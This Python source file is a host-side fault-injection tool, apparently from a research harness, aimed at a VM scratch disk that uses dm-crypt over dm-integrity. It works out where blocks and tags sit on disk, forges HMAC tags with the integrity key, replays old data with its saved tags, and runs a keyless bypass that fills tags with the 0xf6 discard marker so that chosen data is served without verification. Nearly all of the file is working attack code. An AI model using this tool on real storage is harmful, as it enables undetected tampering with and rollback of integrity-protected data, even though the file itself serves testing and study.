#!/usr/bin/env python3
"""
tools/fault-inject/inject.py — host-side dm-integrity tamper/bypass tool.

dm-integrity detects *unauthorized* tampering. It does nothing against an
attacker who sits on the backing storage and either (a) holds the integrity key
and can recompute tags, or (b) simply replays old (data,tag) pairs it saved
earlier. This tool gives an attacker on the host both capabilities against the
guest's plain virtio scratch disk
(build/vm/scratch.img), which carries a dm-crypt-over-dm-integrity volume.

dm-integrity here runs in 'D' (direct / no-journal) mode, so each block's data
and HMAC tag live at FIXED, separate on-disk locations (no journal indirection).
Those two base offsets are measured once by setup.sh's calibration step and
written to a small calib file; this tool reads them. For dm-integrity logical
block j (0-based, within the first interleave "area"):

    data_j = data0_off + j * block_size      (the 4096-byte data block)
    tag_j  = tag0_off  + j * tag_size         (its 32-byte HMAC tag)

The tag the kernel stores is, per kernel/drivers/md/dm-integrity.c
:integrity_sector_checksum_shash():

    HMAC-SHA256(key, [salt[16] if SB_FLAG_FIXED_HMAC] || le64(j*8) || data[4096])

salt and the FIXED_HMAC flag are read straight out of the on-disk superblock
(magic "integrt"@0, flags@24, salt@48), so we match the kernel exactly. With
dm-crypt stacked above, `data` is dm-crypt's CIPHERTEXT — patching it is an
*uncontrolled* fault (garbled within each 16-byte AES-XTS block) while the
re-forged tag keeps the kernel from raising EIO.

Subcommands
-----------
  patch    overwrite/flip bytes in block j's data and re-forge its tag (needs key)
  rand     fill a region of block j with os.urandom and re-forge its tag (needs key)
  discard  write chosen bytes (--patch-hex) or garbage, tag = 0xf6 filler (NO key;
           needs the volume opened --allow-discards)
  capture  save block j's data + tag to a file (NO key) — the replay snapshot
  restore  write a saved (data,tag) back to block j (NO key) — rollback / replay
  patch/rand take --corrupt-only to skip the tag update (keyless detection → EIO).

All subcommands take --calib <file> (data0_off/tag0_off/block_size/tag_size).
Exit status: 0 on success, non-zero on error.
"""

import argparse
import hashlib
import hmac
import os
import struct
import sys

SB_MAGIC = b"integrt"
SB_LOG2_INTERLEAVE_OFF = 9
SB_FLAGS_OFF = 24
SB_SALT_OFF = 48
SALT_SIZE = 16
SB_FLAG_FIXED_HMAC = 0x10


def die(msg):
    sys.stderr.write("[inject] error: %s\n" % msg)
    sys.exit(1)


def log(msg):
    sys.stderr.write("[inject] %s\n" % msg)


def read_calib(path):
    """Parse setup.sh's calib file into ints."""
    cal = {}
    try:
        with open(path) as f:
            for line in f:
                line = line.strip()
                if "=" in line:
                    k, v = line.split("=", 1)
                    cal[k.strip()] = int(v.strip())
    except OSError as e:
        die("cannot read calib %s: %s (run setup.sh in the guest, then fetch it)" % (path, e))
    for k in ("data0_off", "tag0_off", "block_size", "tag_size"):
        if k not in cal:
            die("calib %s is missing %s" % (path, k))
    return cal


def read_superblock(fh):
    """Return (fixed_hmac, salt, area_blocks) from the on-disk superblock."""
    fh.seek(0)
    sb = fh.read(512)
    if sb[:len(SB_MAGIC)] != SB_MAGIC:
        die("scratch image has no dm-integrity superblock (magic=%r); run setup.sh first"
            % sb[:8])
    flags = struct.unpack_from("<I", sb, SB_FLAGS_OFF)[0]
    salt = sb[SB_SALT_OFF:SB_SALT_OFF + SALT_SIZE]
    log2_interleave = sb[SB_LOG2_INTERLEAVE_OFF]
    return bool(flags & SB_FLAG_FIXED_HMAC), salt, log2_interleave


def block_locations(cal, block):
    data_off = cal["data0_off"] + block * cal["block_size"]
    tag_off = cal["tag0_off"] + block * cal["tag_size"]
    return data_off, tag_off


def forge_tag(key, salt, fixed_hmac, sector, data):
    msg = bytearray()
    if fixed_hmac:
        msg += salt
    msg += struct.pack("<Q", sector)
    msg += data
    return hmac.new(key, bytes(msg), hashlib.sha256).digest()[:32]


def load_key(path):
    try:
        with open(path, "rb") as kf:
            key = kf.read()
    except OSError as e:
        die("cannot read integrity key %s: %s" % (path, e))
    if not key:
        die("integrity key file is empty")
    return key


def check_block(cal, block, fh):
    if block < 0:
        die("block index must be >= 0")
    _, _, log2_interleave = read_superblock(fh)
    spb = cal["block_size"] // 512
    area_blocks = (1 << log2_interleave) // spb
    if block >= area_blocks:
        die("block %d is past the first interleave area (%d blocks). The linear "
            "data0/tag0 calibration only holds within area 0; the demo target "
            "files are small and live there. Re-calibrate per-area to go beyond."
            % (block, area_blocks))


def write_block_and_tag(fh, cal, block, data, key_path, corrupt_only):
    data_off, tag_off = block_locations(cal, block)
    sector = block * (cal["block_size"] // 512)
    fh.seek(data_off)
    fh.write(data)
    if corrupt_only:
        return sector, data_off, tag_off, "tag left STALE (expect EIO on read)"
    fixed_hmac, salt, _ = read_superblock(fh)
    key = load_key(key_path)
    tag = forge_tag(key, salt, fixed_hmac, sector, data)
    fh.seek(tag_off)
    fh.write(tag)
    return sector, data_off, tag_off, "tag re-forged %s" % tag[:8].hex()


def read_data_block(fh, cal, block):
    data_off, _ = block_locations(cal, block)
    fh.seek(data_off)
    data = bytearray(fh.read(cal["block_size"]))
    if len(data) < cal["block_size"]:
        die("block %d data is past the end of the image" % block)
    return data


def sync(fh):
    fh.flush()
    os.fsync(fh.fileno())


def cmd_patch(args):
    cal = read_calib(args.calib)
    if not args.corrupt_only and not args.integrity_key:
        die("integrity_key is required unless --corrupt-only (keyless detection)")
    try:
        patch = bytes.fromhex(args.patch_hex)
    except ValueError:
        die("patch-hex %r is not valid hex" % args.patch_hex)
    if not patch:
        die("patch-hex is empty")
    if not (0 <= args.offset and args.offset + len(patch) <= cal["block_size"]):
        die("patch of %d bytes at offset %d overruns the %d-byte block"
            % (len(patch), args.offset, cal["block_size"]))
    with open(args.image, "r+b") as fh:
        check_block(cal, args.block, fh)
        data = read_data_block(fh, cal, args.block)
        old = bytes(data[args.offset:args.offset + len(patch)])
        if args.flip:
            for i, b in enumerate(patch):
                data[args.offset + i] ^= b
        else:
            data[args.offset:args.offset + len(patch)] = patch
        new = bytes(data[args.offset:args.offset + len(patch)])
        sector, doff, toff, action = write_block_and_tag(
            fh, cal, args.block, bytes(data), args.integrity_key, args.corrupt_only)
        sync(fh)
    log("patch blk %d off %d (data@%d tag@%d sector %d): %s -> %s ; %s"
        % (args.block, args.offset, doff, toff, sector, old.hex(), new.hex(), action))


def cmd_rand(args):
    cal = read_calib(args.calib)
    if not args.corrupt_only and not args.integrity_key:
        die("integrity_key is required unless --corrupt-only (keyless detection)")
    if not (0 < args.count <= cal["block_size"] - args.offset):
        die("count must be in (0, %d]" % (cal["block_size"] - args.offset))
    with open(args.image, "r+b") as fh:
        check_block(cal, args.block, fh)
        data = read_data_block(fh, cal, args.block)
        data[args.offset:args.offset + args.count] = os.urandom(args.count)
        sector, doff, toff, action = write_block_and_tag(
            fh, cal, args.block, bytes(data), args.integrity_key, args.corrupt_only)
        sync(fh)
    log("rand blk %d off %d count %d (data@%d tag@%d sector %d): %s"
        % (args.block, args.offset, args.count, doff, toff, sector, action))


def cmd_capture(args):
    cal = read_calib(args.calib)
    with open(args.image, "rb") as fh:
        check_block(cal, args.block, fh)
        data_off, tag_off = block_locations(cal, args.block)
        fh.seek(data_off); data = fh.read(cal["block_size"])
        fh.seek(tag_off);  tag = fh.read(cal["tag_size"])
    if len(data) < cal["block_size"] or len(tag) < cal["tag_size"]:
        die("block %d is past the end of the image" % args.block)
    with open(args.savefile, "wb") as sf:
        sf.write(data); sf.write(tag)
    log("capture blk %d -> %s (%d data + %d tag bytes)"
        % (args.block, args.savefile, cal["block_size"], cal["tag_size"]))


def cmd_restore(args):
    cal = read_calib(args.calib)
    want = cal["block_size"] + cal["tag_size"]
    with open(args.savefile, "rb") as sf:
        rec = sf.read()
    if len(rec) != want:
        die("%s is %d bytes, expected %d (block_size+tag_size)" % (args.savefile, len(rec), want))
    data, tag = rec[:cal["block_size"]], rec[cal["block_size"]:]
    with open(args.image, "r+b") as fh:
        check_block(cal, args.block, fh)
        data_off, tag_off = block_locations(cal, args.block)
        fh.seek(data_off); fh.write(data)
        fh.seek(tag_off);  fh.write(tag)
        sync(fh)
    log("restore blk %d <- %s (replay: stale data + its still-valid tag)"
        % (args.block, args.savefile))


DISCARD_FILLER = 0xf6


def cmd_discard(args):
    """KEYLESS bypass: write a region of block j's data (attacker-chosen bytes via
    --patch-hex, or garbled os.urandom otherwise) AND overwrite its whole tag with
    DISCARD_FILLER (0xf6). On a dm-integrity device opened with --allow-discards
    (internal-hash mode), the kernel treats the all-0xf6 tag as a discarded block
    and serves the data WITHOUT verifying it — no integrity key needed, so
    --patch-hex is a genuinely keyless CONTROLLED write, not just corruption."""
    cal = read_calib(args.calib)
    if not (0 < args.count <= cal["block_size"] - args.offset):
        die("count must be in (0, %d]" % (cal["block_size"] - args.offset))
    if args.patch_hex is not None:
        try:
            content = bytes.fromhex(args.patch_hex)
        except ValueError:
            die("patch-hex %r is not valid hex" % args.patch_hex)
        if len(content) != args.count:
            die("patch-hex is %d bytes, count says %d" % (len(content), args.count))
        kind = "chosen content"
    else:
        content = os.urandom(args.count)
        kind = "garbled data"
    with open(args.image, "r+b") as fh:
        check_block(cal, args.block, fh)
        data = read_data_block(fh, cal, args.block)
        data[args.offset:args.offset + args.count] = content
        data_off, tag_off = block_locations(cal, args.block)
        fh.seek(data_off); fh.write(bytes(data))
        fh.seek(tag_off);  fh.write(bytes([DISCARD_FILLER]) * cal["tag_size"])
        sync(fh)
    log("discard blk %d off %d count %d (data@%d tag@%d): %s + tag set to "
        "0x%02x*%d (DISCARD_FILLER) — NO KEY"
        % (args.block, args.offset, args.count, data_off, tag_off,
           kind, DISCARD_FILLER, cal["tag_size"]))


def main():
    ap = argparse.ArgumentParser(prog="inject.py", description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    def common(p):
        p.add_argument("image"); p.add_argument("block", type=int)
        p.add_argument("--calib", required=True, help="calib file from setup.sh")

    p = sub.add_parser("patch"); common(p)
    p.add_argument("offset", type=int); p.add_argument("patch_hex")
    p.add_argument("integrity_key", nargs="?", default=None,
                   help="raw HMAC key; required UNLESS --corrupt-only")
    p.add_argument("--corrupt-only", action="store_true")
    p.add_argument("--flip", action="store_true", help="XOR instead of overwrite")
    p.set_defaults(func=cmd_patch)

    p = sub.add_parser("rand"); common(p)
    p.add_argument("offset", type=int); p.add_argument("count", type=int)
    p.add_argument("integrity_key", nargs="?", default=None)
    p.add_argument("--corrupt-only", action="store_true")
    p.set_defaults(func=cmd_rand)

    p = sub.add_parser("discard"); common(p)
    p.add_argument("offset", type=int); p.add_argument("count", type=int)
    p.add_argument("--patch-hex", default=None,
                    help="write these exact bytes (hex) instead of random garbage; "
                         "still needs no key (see cmd_discard docstring)")
    p.set_defaults(func=cmd_discard)

    p = sub.add_parser("capture"); common(p)
    p.add_argument("savefile")
    p.set_defaults(func=cmd_capture)

    p = sub.add_parser("restore"); common(p)
    p.add_argument("savefile")
    p.set_defaults(func=cmd_restore)

    args = ap.parse_args()
    try:
        args.func(args)
    except OSError as e:
        die("I/O error: %s" % e)


if __name__ == "__main__":
    main()
